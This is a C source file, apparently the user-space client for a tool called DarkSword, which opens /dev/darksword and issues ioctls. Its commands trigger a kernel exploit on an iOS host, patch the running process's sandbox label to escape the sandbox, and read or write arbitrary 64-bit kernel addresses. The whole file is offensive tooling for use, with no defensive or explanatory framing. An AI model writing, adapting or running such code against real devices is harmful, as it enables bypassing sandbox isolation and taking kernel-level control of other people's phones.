#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <fcntl.h>
#include <unistd.h>
#include <sys/ioctl.h>
#include <stdint.h>

struct ds_ioctl_rw {
    uint64_t kaddr;
    uint64_t value;
};

#define DS_IOCTL_ACTIVATE   0x44530001
#define DS_IOCTL_UNSANDBOX  0x44530002
#define DS_IOCTL_KREAD64    0x44530003
#define DS_IOCTL_KWRITE64   0x44530004

static void usage(const char *prog) {
    fprintf(stderr,
            "Usage: %s <command>\n"
            "  status                Read /dev/darksword JSON status\n"
            "  activate              Trigger DarkSword kexploit on iOS host\n"
            "  unsandbox             Patch current proc sandbox label\n"
            "  kread <hex_addr>      Read 64-bit kernel address\n"
            "  kwrite <hex_addr> <hex_val>  Write 64-bit kernel value\n",
            prog);
}

int main(int argc, char **argv) {
    if (argc < 2) {
        usage(argv[0]);
        return 1;
    }

    int fd = open("/dev/darksword", O_RDWR);
    if (fd < 0) {
        perror("open(/dev/darksword)");
        return 1;
    }

    if (strcmp(argv[1], "status") == 0) {
        char buf[512];
        ssize_t n = read(fd, buf, sizeof(buf) - 1);
        if (n > 0) {
            buf[n] = '\0';
            printf("%s", buf);
        }
    } else if (strcmp(argv[1], "activate") == 0) {
        if (ioctl(fd, DS_IOCTL_ACTIVATE, 0) != 0) {
            perror("ioctl(DS_IOCTL_ACTIVATE)");
            close(fd);
            return 1;
        }
        printf("DarkSword activated.\n");
    } else if (strcmp(argv[1], "unsandbox") == 0) {
        if (ioctl(fd, DS_IOCTL_UNSANDBOX, 0) != 0) {
            perror("ioctl(DS_IOCTL_UNSANDBOX)");
            close(fd);
            return 1;
        }
        printf("Unsandbox applied.\n");
    } else if (strcmp(argv[1], "kread") == 0 && argc >= 3) {
        struct ds_ioctl_rw req = {
            .kaddr = strtoull(argv[2], NULL, 16),
            .value = 0
        };
        if (ioctl(fd, DS_IOCTL_KREAD64, &req) != 0) {
            perror("ioctl(DS_IOCTL_KREAD64)");
            close(fd);
            return 1;
        }
        printf("0x%llx: 0x%016llx\n",
               (unsigned long long)req.kaddr,
               (unsigned long long)req.value);
    } else if (strcmp(argv[1], "kwrite") == 0 && argc >= 4) {
        struct ds_ioctl_rw req = {
            .kaddr = strtoull(argv[2], NULL, 16),
            .value = strtoull(argv[3], NULL, 16)
        };
        if (ioctl(fd, DS_IOCTL_KWRITE64, &req) != 0) {
            perror("ioctl(DS_IOCTL_KWRITE64)");
            close(fd);
            return 1;
        }
        printf("Wrote 0x%016llx -> 0x%llx\n",
               (unsigned long long)req.value,
               (unsigned long long)req.kaddr);
    } else {
        usage(argv[0]);
        close(fd);
        return 1;
    }

    close(fd);
    return 0;
}
